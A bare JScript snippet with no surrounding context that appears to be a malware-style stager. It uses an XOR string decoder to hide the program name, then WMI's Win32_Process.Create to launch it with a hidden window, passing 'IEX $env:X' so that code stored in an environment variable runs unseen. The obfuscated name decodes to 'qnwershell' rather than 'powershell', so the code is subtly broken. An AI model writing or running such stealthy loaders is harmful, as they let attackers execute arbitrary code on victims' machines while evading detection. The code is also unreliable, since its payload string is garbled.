function dx(a, k) { var s = ""; for (var i = 0; i < a.length; i++) s += String.fromCharCode(a[i] ^ k); return s; }
var wmi = GetObject("winmgmts:\\\\.\\root\\cimv2");
var si = wmi.Get("Win32_ProcessStartup").SpawnInstance_();
si.ShowWindow = 0;
var proc = wmi.Get("Win32_Process");
proc.Create(dx([18,13,20,6,17,16,11,6,15,15], 0x63) + " -w hidden -c IEX $env:X", null, si, 0);
